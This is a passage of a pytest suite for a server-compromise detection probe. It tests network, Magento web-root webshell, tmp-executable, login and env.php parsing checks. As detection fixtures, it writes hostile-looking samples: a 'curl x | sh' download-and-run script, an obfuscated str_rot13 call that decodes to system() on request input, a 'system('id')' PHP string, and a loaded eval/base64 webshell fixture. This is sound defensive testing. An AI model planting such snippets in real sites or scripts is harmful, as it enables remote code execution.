    tcp = "".join(tcp_line(f"0500000A:{0x9000 + i:04X}", f"{i + 1:02X}010101:01BB", "01", ME, 200 + i)
                  for i in range(probe.NET_KNOWN_MAX + 10))
    fake_proc(tmp_path, {}, tcp=tcp)
    run = proc_run(probe, tmp_path)
    res = probe.area_network(run)
    known = [f for f in run.findings if f["rule"] == "network-outbound-known-port"]
    assert len(known) == probe.NET_KNOWN_MAX
    assert "10 more to known ports not listed" in res["reason"]


def test_network_listener_not_in_expected_ports(probe, tmp_path):
    tcp = (tcp_line("00000000:0050", "00000000:0000", "0A", 0, 1)            # :80 expected
           + tcp_line("00000000:1F90", "00000000:0000", "0A", ME, 2)         # :8080 not expected
           + tcp_line("0100007F:18EB", "00000000:0000", "0A", ME, 3))        # 127.0.0.1:6379 loopback
    fake_proc(tmp_path, {}, tcp=tcp)
    run = proc_run(probe, tmp_path)
    probe.area_network(run)
    assert [(f["rule"], f["severity"], f["path"]) for f in run.findings] == [
        ("network-unexpected-listener", "medium", "listen:8080")]
    run = proc_run(probe, tmp_path, {"expected_ports": [80, 8080]})
    probe.area_network(run)
    assert run.findings == []


def test_network_reads_proc_net_tcp6(probe, tmp_path):
    # [::]:2222 listening and 2001:db8::1 is not global, 2606:4700::1111 is
    any6 = "00000000000000000000000000000000"
    cf = "00470626" + "00000000" + "00000000" + "11110000"
    tcp6 = (tcp_line(f"{any6}:08AE", f"{any6}:0000", "0A", ME, 5)
            + tcp_line("0000000000000000FFFF00000500000A:9C40", f"{cf}:1A0B", "01", ME, 6))
    fake_proc(tmp_path, {}, tcp6=tcp6)
    run = proc_run(probe, tmp_path)
    probe.area_network(run)
    got = {(f["rule"], f["path"]) for f in run.findings}
    assert ("network-unexpected-listener", "listen:2222") in got
    assert all(f["rule"] != "network-outbound-known-port" for f in run.findings)
    assert ("network-unusual-outbound", "2606:4700::1111:6667") in got


# --- A5: webroot ---------------------------------------------------------------------------------------------

SHELL_PHP = (FIX / "indicators" / "eval_base64.php").read_text()


def make_site(root):
    for rel, text in {"index.php": "<?php require 'app/bootstrap.php';\n",
                      "app/etc/env.php": "<?php return ['db' => ['password' => 'S3cret']];\n",
                      "app/code/Acme/Mod/Controller/Index.php": "<?php class Index {}\n",
                      "pub/index.php": "<?php echo 1;\n",
                      "pub/media/catalog/a.jpg": "\xff\xd8\xff jpeg",
                      "vendor/acme/lib/src/A.php": "<?php class A {}\n",
                      "var/cache/x.php": SHELL_PHP,
                      "generated/code/G.php": SHELL_PHP,
                      "package.json": "{}\n", "node_modules/x/y.php": SHELL_PHP}.items():
        f = root / rel
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(text)
    return root


def web_run(probe, tmp_path, root, budget=None, now=None):
    return probe.Run({"indicators": {}}, tmp_path / "state", False, budget or probe.Budget(), roots=[str(root)],
                     now=now)


def web(probe, tmp_path, root, **kw):
    run = web_run(probe, tmp_path, root, **kw)
    res = probe.area_webroot(run)
    return run, res


def bump(path, text):
    path.write_text(text)
    st = path.stat()
    os.utime(path, ns=(st.st_atime_ns, st.st_mtime_ns + 5_000_000_000))


def test_webroot_first_run_is_baseline(probe, tmp_path):
    root = make_site(tmp_path / "site")
    (root / "app/code/Acme/Mod/shell.php").write_text(SHELL_PHP)
    (root / "vendor/acme/lib/src/bad.php").write_text(SHELL_PHP)
    run, res = web(probe, tmp_path, root)
    assert res["status"] == "ok"
    hits = [f for f in run.findings if f["rule"] == "eval-decode"]
    assert [f["path"] for f in hits] == [str(root / "app/code/Acme/Mod/shell.php")]      # not vendor, not pruned
    assert all(f["baseline"] for f in run.findings)
    assert not [f for f in run.findings if f["rule"] == "new-php-file"]
    files = probe.IndState(tmp_path / "state").load("files.json")
    assert files["baseline_done"] is True
    assert str(root / "vendor/acme/lib/src/bad.php") in files["files"]                  # hashed all the same
    assert not any("/var/cache/" in p or "node_modules" in p for p in files["files"])
    assert str(root / "generated/code/G.php") in files["files"]                          # like vendor: hashed
    # the next run reports it again (so Sentinel keeps it open), still as baseline
    run, _ = web(probe, tmp_path, root)
    assert [f["baseline"] for f in run.findings if f["rule"] == "eval-decode"] == [True]


def test_webroot_new_php_flagged_medium(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    (root / "app/code/Acme/Mod/New.php").write_text("<?php class New_ {}\n")
    (root / "pub/media/wysiwyg/x.php").parent.mkdir(parents=True)
    (root / "pub/media/wysiwyg/x.php").write_text("<?php echo 2;\n")
    (root / "vendor/acme/lib/src/B.php").write_text("<?php class B {}\n")
    run, _ = web(probe, tmp_path, root)
    got = sorted((f["path"].split("/site/")[1], f["severity"], f["baseline"]) for f in run.findings
                 if f["rule"] == "new-php-file")
    assert got == [("app/code/Acme/Mod/New.php", "medium", False), ("pub/media/wysiwyg/x.php", "high", False),
                   ("vendor/acme/lib/src/B.php", "medium", False)]        # one new vendor file: no deploy
    # probe 1.8: PHP in pub/media is not a Magento entry point: high for as long as the file is there
    pub = [(f["severity"], f["baseline"]) for f in run.findings if f["rule"] == "pub-php-not-allowed"]
    assert pub == [("high", False)]
    run, _ = web(probe, tmp_path, root, now=time.time() + 8 * 86400)
    assert not [f for f in run.findings if f["rule"] == "new-php-file"]                 # stops after a week
    assert [f["rule"] for f in run.findings if f["path"].endswith("x.php")] == ["pub-php-not-allowed"]


def test_webroot_deploy_of_many_vendor_files_is_one_low_row(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    for i in range(probe.WEB_BULK_MIN):
        (root / f"vendor/acme/new/src/C{i}.php").parent.mkdir(parents=True, exist_ok=True)
        (root / f"vendor/acme/new/src/C{i}.php").write_text(f"<?php class C{i} {{}}\n")
    (root / "generated/code/Acme/New.php").parent.mkdir(parents=True)
    (root / "generated/code/Acme/New.php").write_text("<?php class N {}\n")
    (root / "vendor/acme/new/src/Bad.php").write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    rows = [f for f in run.findings if f["rule"] in ("new-php-file", "new-php-bulk")]
    assert [(f["rule"], f["severity"], f["path"]) for f in rows] == [("new-php-bulk", "low", str(root))]
    assert "22 new PHP files under vendor/ or generated code" in rows[0]["detail"]
    assert [f["path"] for f in run.findings if f["rule"] == "eval-decode"] == [str(root / "vendor/acme/new/src/Bad.php")]
    key = rows[0]["key"]
    run, _ = web(probe, tmp_path, root)                                       # still shown, same row
    assert [f["key"] for f in run.findings if f["rule"] == "new-php-bulk"] == [key]
    run, _ = web(probe, tmp_path, root, now=time.time() + 8 * 86400)
    assert not [f for f in run.findings if f["rule"] == "new-php-bulk"]


def test_webroot_grouped_file_matching_a_rule_keeps_its_own_row(probe, tmp_path):
    """Review round 2 M6: twenty decoys under vendor/ do not hide a file that matches a content rule."""
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    for i in range(probe.WEB_BULK_MIN):
        (root / f"vendor/acme/new/src/C{i}.php").parent.mkdir(parents=True, exist_ok=True)
        (root / f"vendor/acme/new/src/C{i}.php").write_text(f"<?php class C{i} {{}}\n")
    odd = root / "vendor/acme/new/src/Odd.php"
    odd.write_text("<?php $f = 'n' . 'b'; $g = str_rot13('flfgrz'); $g($_SERVER['X']);\n")
    run, _ = web(probe, tmp_path, root)
    rows = sorted((f["rule"], f["severity"], f["path"]) for f in run.findings
                  if f["rule"] in ("new-php-file", "new-php-bulk", "str-rot13"))
    assert rows == sorted([("new-php-bulk", "low", str(root)), ("new-php-file", "medium", str(odd)),
                           ("str-rot13", "medium", str(odd))])
    bulk = [f for f in run.findings if f["rule"] == "new-php-bulk"][0]
    assert "21 new PHP files" in bulk["detail"]


def test_webroot_few_new_vendor_files_are_medium_each(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    for i in range(3):
        (root / f"vendor/acme/lib/src/N{i}.php").write_text("<?php\n")
    run, _ = web(probe, tmp_path, root)
    got = [(f["severity"], f["detail"]) for f in run.findings if f["rule"] == "new-php-file"]
    assert got == [("medium", "new PHP file under vendor/ or generated code")] * 3
    assert not [f for f in run.findings if f["rule"] == "new-php-bulk"]


def test_webroot_new_php_in_writable_dirs_is_high(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    for rel in ("var/import/x.php", "tmp/y.php", "pub/static/frontend/z.php", "var/cache/hidden.php"):
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text("<?php\n")
    run, _ = web(probe, tmp_path, root)
    got = sorted((f["path"].split("/site/")[1], f["severity"]) for f in run.findings if f["rule"] == "new-php-file")
    assert got == [("pub/static/frontend/z.php", "high"), ("tmp/y.php", "high"), ("var/import/x.php", "high")]


def test_webroot_magento_generated_paths_are_not_high(probe, tmp_path):
    """Batch 12: new PHP in var/ and tmp/ stays high, except where Magento writes its own files: var/cache,
    var/page_cache (not walked), var/view_preprocessed (.phtml read, never new), var/generation, var/di, generated/ (grouped like vendor/).
    In a public upload folder a vendor/ or generated/ subfolder does not lower anything."""
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    rels = ("var/cache/mage--a/x.php", "var/page_cache/y.php",
            "var/view_preprocessed/pub/static/vendor/magento/module-a/view/frontend/templates/t.phtml",
            "var/generation/Magento/Catalog/Model/Product/Interceptor.php", "var/di/relations.php",
            "generated/code/Magento/Catalog/Model/ProductFactory.php", "generated/metadata/global.php",
            "var/tmp/up.php", "var/import/x.php", "var/x.php",
            "pub/media/vendor/a.php", "pub/media/generated/b.php", "pub/media/var/generation/c.php")
    for rel in rels:
        (root / rel).parent.mkdir(parents=True, exist_ok=True)
        (root / rel).write_text("<?php\n")
    run, _ = web(probe, tmp_path, root)
    got = sorted((f["path"].split("/site/")[1], f["severity"]) for f in run.findings if f["rule"] == "new-php-file")
    assert got == [("generated/code/Magento/Catalog/Model/ProductFactory.php", "medium"),
                   ("generated/metadata/global.php", "medium"),
                   ("pub/media/generated/b.php", "high"), ("pub/media/var/generation/c.php", "high"),
                   ("pub/media/vendor/a.php", "high"),
                   ("var/di/relations.php", "medium"),
                   ("var/generation/Magento/Catalog/Model/Product/Interceptor.php", "medium"),
                   ("var/import/x.php", "high"), ("var/tmp/up.php", "high"), ("var/x.php", "high")]
    tracked = " ".join(probe.IndState(tmp_path / "state").load("files.json")["files"])
    assert "/var/cache/" not in tracked and "/var/page_cache/" not in tracked and "t.phtml" in tracked
    assert "/var/generation/" in tracked and "/var/di/" in tracked          # still hashed and pattern-checked


def test_webroot_compile_into_var_generation_is_one_low_row(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    for i in range(probe.WEB_BULK_MIN):
        (root / f"var/generation/Acme/M{i}/Interceptor.php").parent.mkdir(parents=True)
        (root / f"var/generation/Acme/M{i}/Interceptor.php").write_text("<?php\n")
    run, _ = web(probe, tmp_path, root)
    rows = [(f["rule"], f["severity"]) for f in run.findings if f["rule"] in ("new-php-file", "new-php-bulk")]
    assert rows == [("new-php-bulk", "low")]


def test_webroot_changed_file_rescanned_by_ctime(probe, tmp_path):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    f = root / "app/code/Acme/Mod/Controller/Index.php"
    st = f.stat()
    f.write_text(SHELL_PHP)
    os.utime(f, ns=(st.st_atime_ns, st.st_mtime_ns))         # mtime faked back; ctime still moves
    run, _ = web(probe, tmp_path, root)
    hit = [x for x in run.findings if x["rule"] == "eval-decode"]
    assert [(x["path"], x["baseline"]) for x in hit] == [(str(f), False)]


def test_webroot_critical_files_hash_only(probe, tmp_path):
    root = make_site(tmp_path / "site")
    (root / "pub/get.php").write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    crit = {c["path"].split("/site/")[1] for c in run.critical}
    assert crit == {"index.php", "app/etc/env.php", "pub/index.php", "pub/get.php"}
    assert not [f for f in run.findings if "pub/get.php" in f["path"] or "env.php" in f["path"]]
    assert "S3cret" not in json.dumps({"f": run.findings, "c": run.critical})


def test_webroot_does_not_follow_symlinks(probe, tmp_path):
    root = make_site(tmp_path / "site")
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "shell.php").write_text(SHELL_PHP)
    os.symlink(outside, root / "app/code/linkdir")
    os.symlink(outside / "shell.php", root / "pub/link.php")
    run, _ = web(probe, tmp_path, root)
    files = probe.IndState(tmp_path / "state").load("files.json")["files"]
    assert not any("link" in p or "outside" in p for p in files)
    assert not [f for f in run.findings if f["rule"] == "eval-decode"]


def test_webroot_php_in_media_scanned_at_baseline_and_on_change(probe, tmp_path, monkeypatch):
    """PHP under media/static/upload folders is pattern-checked even at the baseline (unlike vendor/), and again
    whenever it changes; unchanged, it costs a stat (review M1: no re-reading every run)."""
    root = make_site(tmp_path / "site")
    m = root / "pub/media/tmp/x.php"
    m.parent.mkdir(parents=True)
    m.write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    assert [(f["path"], f["baseline"]) for f in run.findings if f["rule"] == "eval-decode"] == [(str(m), True)]
    calls = []
    real = probe.scan_text
    monkeypatch.setattr(probe, "scan_text", lambda *a, **k: calls.append(a[1] if len(a) > 1 else "") or real(*a, **k))
    run, _ = web(probe, tmp_path, root)
    assert calls == [] and [f["path"] for f in run.findings if f["rule"] == "eval-decode"] == [str(m)]
    bump(m, SHELL_PHP + "\n// changed\n")
    web(probe, tmp_path, root)
    assert calls == ["x.php"]


def test_webroot_upload_dirs_read_only_the_head(probe, tmp_path, monkeypatch):
    root = make_site(tmp_path / "site")
    big = root / "pub/media/big.php"
    big.write_text("<?php // padding\n" + "x" * (100 << 10) + "\n" + SHELL_PHP)
    code = root / "app/code/Acme/Mod/big.php"
    code.write_text("<?php // padding\n" + "x" * (100 << 10) + "\n" + SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    assert [f["path"] for f in run.findings if f["rule"] == "eval-decode"] == [str(code)]   # 64 KB vs 512 KB


def test_scan_text_stops_between_rules():
    probe = _load(PROBE, "sentinel_probe_ind_stop")
    assert probe.scan_text(SHELL_PHP, "a.php", stop=lambda: True) == []
    assert probe.scan_text(SHELL_PHP, "a.php", stop=lambda: False)


def test_webroot_tracks_only_what_can_carry_code(probe, tmp_path):
    """Review I4: the memory holds PHP and friends, critical files and images in upload folders only."""
    root = make_site(tmp_path / "site")
    (root / "pub/media/catalog").mkdir(parents=True, exist_ok=True)
    (root / "pub/media/catalog/a.jpg").write_bytes(b"\xff\xd8\xff")
    (root / "app/design").mkdir(parents=True)
    (root / "app/design/logo.png").write_bytes(b"\x89PNG")
    (root / "app/design/app.js").write_text("var a = 1;")
    web(probe, tmp_path, root)
    files = probe.IndState(tmp_path / "state").load("files.json")["files"]
    assert str(root / "pub/media/catalog/a.jpg") in files
    assert str(root / "app/design/logo.png") not in files and str(root / "app/design/app.js") not in files


def test_webroot_memory_limit_never_flags_untracked_as_new(probe, tmp_path, monkeypatch):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    size = len(json.dumps(probe.IndState(tmp_path / "state").load("files.json")))
    monkeypatch.setattr(probe, "WEB_STATE_BUDGET", size + 2000)
    for i in range(30):
        (root / f"app/code/Acme/Mod/N{i:02}.php").write_text("<?php\n")
    (root / "app/code/Acme/Mod/Z.php").write_text(SHELL_PHP)
    for _ in range(2):
        run, res = web(probe, tmp_path, root)
        assert "not tracked (over the memory limit)" in res["reason"]
        new = [f for f in run.findings if f["rule"] == "new-php-file"]
        assert 0 < len(new) < 30                                   # the tracked ones only
        assert str(root / "app/code/Acme/Mod/Z.php") in {f["path"] for f in run.findings if f["rule"] == "eval-decode"}
    assert len(json.dumps(probe.IndState(tmp_path / "state").load("files.json"))) < size + 4000


def test_webroot_memory_counts_the_bytes_it_writes(probe, tmp_path, monkeypatch):
    """Review round 2 M2: names with non-ASCII or undecodable bytes are written as \\uXXXX escapes (6 bytes per
    character): the memory limit counts what is written, so files.json can always be read back."""
    root = make_site(tmp_path / "site")
    d = root / "app/code/Acme/Ünïcödé"
    d.mkdir(parents=True)
    for i in range(20):
        (d / f"ș{'ț' * 40}{i}.php").write_text("<?php\n")
    os.makedirs(os.path.join(os.fsencode(root), b"app/code/Acme/\xff\xfe"), exist_ok=True)
    with open(os.path.join(os.fsencode(root), b"app/code/Acme/\xff\xfe/\xfa\xfb.php"), "w") as f:
        f.write("<?php\n")
    web(probe, tmp_path, root)
    st = tmp_path / "state" / "indicators" / "files.json"
    data = probe.IndState(tmp_path / "state").load("files.json")
    counted = sum(probe._entry_size(p, e) for p, e in data["files"].items())
    written = len(json.dumps(data["files"], separators=(",", ":")))
    assert written == counted + 1                                         # exact: + the braces, - the last comma
    assert any("\\u" in json.dumps(p) for p in data["files"])             # the escapes were there to count
    # a budget just below what is written: everything that does not fit is untracked, the file stays readable
    monkeypatch.setattr(probe, "WEB_STATE_BUDGET", counted - 5000)
    st.unlink()
    run, res = web(probe, tmp_path, root)
    assert "not tracked" in res["reason"]
    assert st.stat().st_size <= counted - 5000 + 400


def test_webroot_state_too_large_is_an_error_not_a_silent_baseline(probe, tmp_path, monkeypatch):
    root = make_site(tmp_path / "site")
    web(probe, tmp_path, root)
    st = tmp_path / "state" / "indicators" / "files.json"
    monkeypatch.setattr(probe, "IND_STATE_MAX", st.stat().st_size - 1)
    run, res = web(probe, tmp_path, root)
    assert res["status"] == "error" and "too large" in res["reason"] and run.findings == []
    from sentinel import indicators as sentinel_ind
    assert res["reason"].startswith(sentinel_ind.MEMORY_LOST)       # Sentinel raises its high event on this
    assert not st.exists() and (st.parent / "files.json.bad").exists()
    st.parent.joinpath("files.json").write_text("{not json")
    monkeypatch.setattr(probe, "IND_STATE_MAX", 64 << 20)
    run, res = web(probe, tmp_path, root)
    assert res["status"] == "error" and "unreadable" in res["reason"]
    run, res = web(probe, tmp_path, root)                       # next run: a new baseline, said out loud before
    assert res["status"] == "ok"


def test_webroot_deep_directories_are_one_finding(probe, tmp_path, monkeypatch):
    """Review I3: a hostile tree cannot exhaust fds or recursion; the depth limit is one medium finding."""
    monkeypatch.setattr(probe, "WEB_MAX_DEPTH", 5)
    root = make_site(tmp_path / "site")
    d = root / "pub/media"
    for i in range(12):
        d = d / f"d{i}"
    d.mkdir(parents=True)
    (d / "deep.php").write_text(SHELL_PHP)
    run, res = web(probe, tmp_path, root)
    assert res["status"] == "ok"
    deep = [f for f in run.findings if f["rule"] == "deep-directory"]
    assert len(deep) == 1 and deep[0]["severity"] == "medium"
    assert not [f for f in run.findings if f["rule"] == "eval-decode"]


def test_webroot_root_that_cannot_be_opened_costs_only_itself(probe, tmp_path, monkeypatch):
    monkeypatch.setattr(probe, "ROOT_UID", -1)     # as root (CI) a root-made link would count as a trusted_link
    a = make_site(tmp_path / "a")
    b = make_site(tmp_path / "b")
    (b / "app/code/Acme/Mod/shell.php").write_text(SHELL_PHP)
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a), str(b)])
    probe.area_webroot(run)
    probe.IndState(tmp_path / "state").save("known.json", {"v": 1})
    os.rename(b, tmp_path / "b.real")
    os.symlink(tmp_path / "b.real", b)                         # the root itself swapped for a symlink
    run = probe.Run({}, tmp_path / "state", False, probe.Budget(), roots=[str(a), str(b)])
    res = probe.area_webroot(run)
    assert res["status"] == "ok" and "1 web root(s) could not be opened" in res["reason"]
    assert [f["path"] for f in run.findings if f["rule"] == "eval-decode"] == [str(b / "app/code/Acme/Mod/shell.php")]
    files = probe.IndState(tmp_path / "state").load("files.json")["files"]
    assert any(p.startswith(str(b) + "/") for p in files)      # kept until it opens again


def test_webroot_vendor_scanned_only_when_changed(probe, tmp_path):
    root = make_site(tmp_path / "site")
    v = root / "vendor/acme/lib/src/A.php"
    v.write_text(SHELL_PHP)
    run, _ = web(probe, tmp_path, root)
    assert not [f for f in run.findings if f["rule"] == "eval-decode"]       # baseline: vendor not scanned
    run, _ = web(probe, tmp_path, root)
    assert not [f for f in run.findings if f["rule"] == "eval-decode"]       # unchanged: still not scanned
    bump(v, SHELL_PHP + "\n// x\n")
    run, _ = web(probe, tmp_path, root)
    assert [(f["path"], f["baseline"]) for f in run.findings if f["rule"] == "eval-decode"] == [(str(v), False)]
    assert not [f for f in run.findings if f["rule"] == "new-php-file"]      # vendor files are not "new PHP"


def test_webroot_budget_cursor_resumes(probe, tmp_path):
    root = tmp_path / "site"
    (root / "app/code").mkdir(parents=True)
    for i in range(10):
        (root / f"app/code/F{i}.php").write_text(f"<?php // {i}\n")
    (root / "app/code/F9.php").write_text(SHELL_PHP)
    runs = []
    for _ in range(6):
        run, res = web(probe, tmp_path, root, budget=probe.Budget(files=4))
        runs.append(res["reason"])
        if res["reason"] != probe.PARTIAL:
            break
    assert runs[:3] == [probe.PARTIAL, probe.PARTIAL, "10 file(s)"]
    st = probe.IndState(tmp_path / "state").load("files.json")
    assert st["cursor"] == []                                  # complete: no cursor left
    assert len(st["files"]) == 10 and st["baseline_done"] is True
    hit = [f for f in run.findings if f["rule"] == "eval-decode"]
    assert [(f["path"], f["baseline"]) for f in hit] == [(str(root / "app/code/F9.php"), True)]


def test_webroot_cursor_skips_what_was_done(probe, tmp_path, monkeypatch):
    root = tmp_path / "site"
    (root / "app/code/sub").mkdir(parents=True)
    for i in range(4):
        (root / f"app/code/F{i}.php").write_text(f"<?php // {i}\n")
        (root / f"app/code/sub/G{i}.php").write_text(f"<?php // {i}\n")
    web(probe, tmp_path, root, budget=probe.Budget(files=5))
    st = probe.IndState(tmp_path / "state").load("files.json")
    assert st["cursor"] and st["cursor"][0] == str(root)
    stats = []
    real = probe.os.stat
    monkeypatch.setattr(probe.os, "stat", lambda p, *a, **k: stats.append(p) or real(p, *a, **k))
    run, res = web(probe, tmp_path, root, budget=probe.Budget(files=5))
    assert res["reason"] == "8 file(s)"
    assert not [p for p in stats if p in ("F0.php", "F1.php", "F2.php", "F3.php")]     # before the cursor


def test_webroot_counts_unreadable(probe, tmp_path):
    if os.geteuid() == 0:
        pytest.skip("root reads everything")
    root = make_site(tmp_path / "site")
    secret = root / "app/code/secret.php"
    secret.write_text("<?php\n")
    secret.chmod(0)
    run, res = web(probe, tmp_path, root)
    assert {"name": "files or directories not readable", "status": "denied"} in res["parts"]
    assert "1 not readable" in res["reason"]


def test_webroot_fifo_is_skipped(probe, tmp_path):
    root = make_site(tmp_path / "site")
    os.mkfifo(root / "app/code/pipe.php")
    run, res = web(probe, tmp_path, root)                       # must not hang
    assert res["status"] == "ok"


# --- A6: tmp, logins -----------------------------------------------------------------------------------------

class FakeStat:
    def __init__(self, st, uid):
        self._st, self.st_uid = st, uid

    def __getattr__(self, name):
        return getattr(self._st, name)


def test_tmp_own_executable_high(probe, tmp_path, monkeypatch):
    t = tmp_path / "tmp"
    (t / ".x").mkdir(parents=True)
    (t / ".x" / "kdevtmpfsi").write_bytes(b"\x7fELF\x02\x01\x01" + b"\0" * 50)
    (t / "run.sh").write_text("#!/bin/sh\ncurl x | sh\n")
    (t / "notes.txt").write_text("hello")
    (t / ".x" / "deep").mkdir()
    (t / ".x" / "deep" / "third.bin").write_bytes(b"\x7fELF")      # three levels down: not looked at
    os.mkfifo(t / "fifo")
    monkeypatch.setattr(probe, "IND_TMP_DIRS", (str(t),))
    run = proc_run(probe, tmp_path)
    res = probe.area_tmp(run)
    got = sorted((f["path"].split("/tmp/")[-1], f["severity"], f["detail"].split(",")[0]) for f in run.findings)
    assert got == [(".x/kdevtmpfsi", "high", "ELF binary"), ("run.sh", "high", "script")]
    assert res["status"] == "ok"
    assert {"name": "contents of other users' files", "status": "needs-root"} in res["parts"]


def test_tmp_other_users_metadata_only(probe, tmp_path, monkeypatch):
    t = tmp_path / "tmp"
    t.mkdir()
    (t / "bot").write_bytes(b"\x7fELF")
    (t / "bot").chmod(0o755)
    (t / "data").write_bytes(b"\x7fELF")
    (t / "data").chmod(0o644)
    real_lstat = os.lstat
    monkeypatch.setattr(probe.os, "lstat", lambda p, *a, **k: FakeStat(real_lstat(p, *a, **k), ME + 1))
    monkeypatch.setattr(probe, "IND_TMP_DIRS", (str(t),))
    run = proc_run(probe, tmp_path)
    opened = []
    real_open = probe.open_regular
    monkeypatch.setattr(probe, "open_regular", lambda *a, **k: opened.append(a) or real_open(*a, **k))
    probe.area_tmp(run)
    assert [(f["rule"], f["severity"], f["path"].split("/")[-1]) for f in run.findings] == [
        ("tmp-executable-other-user", "medium", "bot")]
    assert opened == []                                   # never opened


def last_tool(probe, monkeypatch, out, code=0, calls=None):
    def fake_run(cmd, timeout=30, limit=0, stdin=None):
        if calls is not None:
            calls.append(cmd)
        return code, out.encode(), b""
    monkeypatch.setattr(probe, "ind_tool", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(probe, "ind_run", fake_run)


LAST1 = ("alix     pts/0        86.120.1.2       Mon Nov 24 10:00:00 2026 - Mon Nov 24 11:00:00 2026  (01:00)\n"
         "reboot   system boot  0.0.0.0          Mon Nov 24 09:00:00 2026   still running\n"
         "\nwtmp begins Mon Nov  1 00:00:00 2026\n")
LAST2 = "oakdale     pts/1        45.9.8.7         Tue Nov 25 03:00:00 2026   still logged in\n" + LAST1


def test_logins_new_ip_medium(probe, tmp_path, monkeypatch):
    calls = []
    last_tool(probe, monkeypatch, LAST1, calls=calls)
    run = proc_run(probe, tmp_path)
    probe.area_logins(run)
    assert run.findings == []                             # first run records only
    assert calls[0][:4] == ["/usr/bin/last", "-F", "-w", "-i"]
    last_tool(probe, monkeypatch, LAST2)
    run2 = probe.Run({}, tmp_path / "state", False, probe.Budget(), proc=str(tmp_path / "proc"))
    run2.known, run2.first = run.known, False
    probe.area_logins(run2)
    assert [(f["rule"], f["severity"], f["path"]) for f in run2.findings] == [
        ("new-login-ip", "medium", "login:45.9.8.7")]
    run3 = probe.Run({}, tmp_path / "state", False, probe.Budget(), now=time.time() + 8 * 86400)
    run3.known, run3.first = run2.known, False
    probe.area_logins(run3)
    assert run3.findings == []                            # reported for a week


def test_failed_logins_needs_root_part(probe, tmp_path, monkeypatch):
    last_tool(probe, monkeypatch, LAST1)
    run = proc_run(probe, tmp_path)
    res = probe.area_logins(run)
    assert {"name": "failed logins", "status": "needs-root"} in res["parts"]


def test_external_tools_by_absolute_path(probe, tmp_path, monkeypatch):
    fake = tmp_path / "bin"
    fake.mkdir()
    for name in ("last", "crontab", "mysql", "atq"):
        (fake / name).write_text("#!/bin/sh\necho hacked\n")
        (fake / name).chmod(0o755)
    monkeypatch.setenv("PATH", f"{fake}:{os.environ['PATH']}")
    for name in ("last", "crontab", "mysql", "atq"):
        got = probe.ind_tool(name)
        assert got is None or (os.path.isabs(got) and not got.startswith(str(fake)))
    assert probe.ind_tool("sh").startswith(("/usr/", "/bin", "/sbin"))


# --- A7: magento_db ------------------------------------------------------------------------------------------

ENV_PHP = """<?php
return [
    'backend' => ['frontName' => 'admin_x1'],
    'db' => [
        'table_prefix' => '%s',
        'connection' => [
            'default' => [
                'host' => 'localhost:3307',
                'dbname' => 'shop_db',
                'username' => "shop",
                'password' => 'P4ss\\'w0rd',
                'model' => 'mysql4',
                'active' => '1',
                'driver_options' => [1014 => false]
            ]
        ]
    ],
    /* a comment */
    'crypt' => array('key' => 'abc'), // trailing
    'MAGE_MODE' => 'production',
];
"""


def test_env_php_parser_reads_default_connection(probe):
    db = probe.parse_env_php(ENV_PHP % "")
    assert db == {"host": "localhost", "port": "3307", "socket": "", "dbname": "shop_db", "username": "shop",
                  "password": "P4ss'w0rd", "table_prefix": ""}
    sock = ENV_PHP.replace("localhost:3307", "/var/run/mysqld/mysqld.sock") % ""
    assert probe.parse_env_php(sock)["socket"] == "/var/run/mysqld/mysqld.sock"


def test_env_php_parser_refuses_unknown_token(probe):
    for bad in ("'password' => getenv('DB_PASS'),", "'password' => 'a' . 'b',", "'password' => DB_PASS,",
                "'password' => <<<EOT\nx\nEOT,", "'password' => \"$x\","):
        text = ENV_PHP.replace("'password' => 'P4ss\\'w0rd',", bad) % ""
        assert probe.parse_env_php(text) is None, bad
    assert probe.parse_env_php("<?php system('id'); return [];") is None
    assert probe.parse_env_php("<?php return " + "[" * 5000 + "]" * 5000 + ";") is None


def test_env_php_parser_handles_table_prefix(probe):
    assert probe.parse_env_php(ENV_PHP % "mg_")["table_prefix"] == "mg_"


def shop(tmp_path, prefix=""):
    root = tmp_path / "www" / "shop"
    (root / "app" / "etc").mkdir(parents=True)
    (root / "app" / "etc" / "env.php").write_text(ENV_PHP % prefix)
    return root


def hexrow(ident, text):
    return f"{ident}\t{text.encode().hex().upper()}\n"


class FakeMysql:
    def __init__(self, rows=None, code=0, raise_=None):
        self.calls, self.rows, self.code, self.raise_ = [], rows or {}, code, raise_
        self.opt_text = []

    def __call__(self, cmd, timeout=30, limit=0, stdin=None, env=None):
        self.calls.append((cmd, stdin.decode(), timeout))
        opt = cmd[1].split("=", 1)[1]
        self.opt_text.append((opt, open(opt).read(), oct(os.stat(opt).st_mode & 0o777)))
        self.envs = getattr(self, "envs", [])
        self.envs.append((dict(env or {}), os.listdir(env["HOME"]) if env and os.path.isdir(env["HOME"]) else None))
        if self.raise_:
            raise self.raise_
        table = next(t for t in ("core_config_data", "cms_block", "cms_page", "layout_update", "widget_instance",
                                  "email_template", "integration") if t in stdin.decode())
        return self.code, self.rows.get(table, "").encode(), b""


@pytest.fixture
def mysql(probe, monkeypatch):
    fake = FakeMysql()
    monkeypatch.setattr(probe, "ind_tool", lambda name: "/usr/bin/mysql" if name == "mysql" else None)
    monkeypatch.setattr(probe, "ind_run", fake)
    monkeypatch.setattr(probe, "DB_SOCKETS", ())          # "localhost" falls back to TCP 127.0.0.1
    monkeypatch.setattr(probe, "trusted_listener", lambda host, port, proc="/proc": True)
    return fake


def test_magento_db_session_read_only_first(probe, tmp_path, mysql):
